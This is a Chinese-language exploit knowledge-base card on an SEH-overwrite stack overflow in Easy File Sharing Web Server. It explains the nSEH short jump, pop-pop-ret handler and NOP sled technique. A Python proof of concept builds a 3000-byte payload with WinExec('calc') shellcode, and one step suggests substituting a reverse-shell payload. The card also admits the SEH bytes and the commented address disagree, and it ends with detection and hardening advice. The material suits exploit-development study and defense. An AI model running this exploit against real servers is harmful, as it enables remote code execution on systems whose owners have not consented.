---
id: binary-pwn-stack-win32-easy-file-sharing-seh-pop-pop-ret-jmp-nseh
title: Easy File Sharing Web Server 超长路径栈溢出覆盖 SEH：nSEH 短跳 0x14 + pop pop ret + NOP sled 执行 WinExec shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: win32-easy-file-sharing-seh-nseh-shortjump-pop-pop-ret
tags:
- pwn
- stack
- windows
- seh
- eip
- shellcode
- exploit-dev
- web-service
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1260
  verified_at: '2026-12-14T16:34:52+08:00'
  notes: 已对照原文核对：3000 字节溢出覆盖 SEH、pad 为 /.:/ + a*53、nseh EB 14、pop pop ret、20 字节 NOP sled 与 WinExec calc shellcode 均与原文一致；原文 seh 字节与注释地址不一致已在卡内注明；原文未标注受影响版本。
url: /docs/binary/pwn/stack/binary-pwn-stack-win32-easy-file-sharing-seh-pop-pop-ret-jmp-nseh/
draft: false
kb_aliases:
- Easy File Sharing SEH
- Easy File Sharing 栈溢出
- nSEH EB 14
- pop pop ret 0x100194bf
- SEH 四段布局
- WinExec calc shellcode
- junk nseh seh nops shellcode
---

## 一句话结论

32 位 Windows Web 文件共享服务对超长路径/文件名缺少长度校验，约 3000 字节输入覆盖栈上 SEH 链；按 `pad + nseh + seh + nops + shellcode` 布局，把 nSEH 填 `\xeb\x14\x90\x90`、SEH handler 填模块内 `pop pop ret`，异常分发时 handler 的 `pop pop ret` 返回后落入 nSEH 短跳，越过 SEH 字段进入 NOP sled 执行 WinExec("calc") shellcode。

## 原理

- **SEH 记录在栈上**：每个 `EXCEPTION_REGISTRATION_RECORD` 含 next SEH 与 handler 两个指针。栈溢出覆盖该结构后，异常分发会调用被覆盖的 handler，控制流因此可控。
- **pop pop ret 的作用**：异常分发调用 handler 时栈上有两个参数；handler 地址填 `pop; pop; ret` 时，两次 pop 弹掉参数，`ret` 把栈上的 next SEH 指针弹入 EIP，攻击者获得第二次执行流控制。
- **nSEH 短跳**：nSEH 只有 4 字节，放 `\xeb\x14\x90\x90`：`EB 14` 从下一条指令起向前跳 0x14 字节，恰好越过 4 字节 SEH 字段与后续 16 字节，落入 SEH 之后的 NOP sled（20 个 `\x90`），再滑入 shellcode。
- **pad 以 `"/.:/"` 开头**：`/.:/` 是目标 Web 服务 URL 解析可接受的路径序列，也常见于其他 Windows 程序的填充习惯；其后补 53 个 `a` 把偏移对齐到 nSEH。
- **shellcode**：手工 WinExec("calc")——`xor ecx,ecx; push ecx; push 0x636c6163 ("calc"); push esp; mov eax,0x7c8623AD (kernel32!WinExec); call eax`。
- **为什么成立**：SEH 覆盖把异常分发重定向到 pop pop ret；nSEH 短跳 + NOP sled 解决 4 字节空间限制与地址误差；DEP 关闭时栈上 shellcode 可直接执行。

## 触发条件

- 32 位 Windows Web 服务/客户端对超长路径或文件名无长度校验，异常发生时栈上 SEH 记录可被覆盖；
- 程序未启用 SafeSEH/SEHOP（或可绕过），模块地址可预测（无 ASLR 或可接受），能找到 `pop pop ret`；
- 栈可执行（DEP 关闭）或另有绕过。

## 利用步骤

1. 发送约 3000 字节 `A` 触发崩溃，调试器查看 SEH 链，确认 handler 被 `0x61616161` 覆盖（显示 CORRUPT ENTRY）。
2. 用 pattern 定位 nSEH 与 handler 偏移；用 mona seh / ROPgadget 搜索 `pop pop ret`（原文注释为 0x100194bf，属程序模块）。
3. 按 `pad + nseh + seh + nops + shellcode` 构造，总长 ljust 到 3000；pad 用 `"/.:/" + "a"*53`。
4. 触发异常，调试器验证执行顺序：pop pop ret → nSEH 短跳 → NOP sled → shellcode。
5. 用 msfvenom `windows/exec CMD=calc` 或反弹 shell 载荷替换手写 shellcode 验证。

## PoC

```python
pad = "/.:/"          # 目标 URL 解析可接受的路径序列
pad += "a" * 53       # 对齐到 nSEH
nseh = "\xeb\x14\x90\x90"   # jmp 0x14; nop; nop
seh  = "\x58\x88\x01\x10"   # 原文注释 0x100194bf pop pop ret（字节与注释不一致，以调试确认地址为准）
nops = "\x90" * 20
shellcode  = "\x31\xC9"                    # xor ecx,ecx
shellcode += "\x51"                        # push ecx
shellcode += "\x68\x63\x61\x6C\x63"        # push 0x636c6163 -> "calc"
shellcode += "\x54"                        # push esp
shellcode += "\xB8\xAD\x23\x86\x7C"        # mov eax,0x7c8623AD (kernel32!WinExec)
shellcode += "\xFF\xD0"                    # call eax

exploit = (pad + nseh + seh + nops + shellcode).ljust(3000, 'a')
```

## 变体与关联

- SEH + egghunter（SEH 记录后空间不足时）：见 [[binary-pwn-stack-win32-seh-shortjump-egghunter-gmon]]、[[binary-pwn-stack-win32-short-buffer-egghunter-second-stage-other-commands]]。
- ASCII→Unicode 转换下的 SEH 覆盖（宽字符 + venetian + alpha2）：见 [[binary-pwn-stack-win32-ascii-to-unicode-seh-venetian-alpha2]]。
- Office RTF 溢出的 SEH 路线与 retn 0x14 布局：见 [[binary-pwn-stack-cve-2010-3333-qmemcpy-length-retn14-seh-variant]]。
- SafeSEH/SEHOP 场景下的表伪造绕过：见 [[binary-pwn-stack-win32-except-handler4-scope-table-forgery-gs-cookie]]。

## 检测与防御

- 编译启用 SafeSEH、SEHOP、/GS、DEP 与 ASLR；对 URL 路径/文件名做长度与字符集校验。
- 检测：服务进程崩溃时 SEH 链出现 CORRUPT ENTRY、handler 指向栈区或非模块地址；请求路径出现 `/.:/` 与超长 `a` 填充。
- 部署 EMET/Exploit Protection 强制 SEHOP，减少 SEH 覆盖可用面。
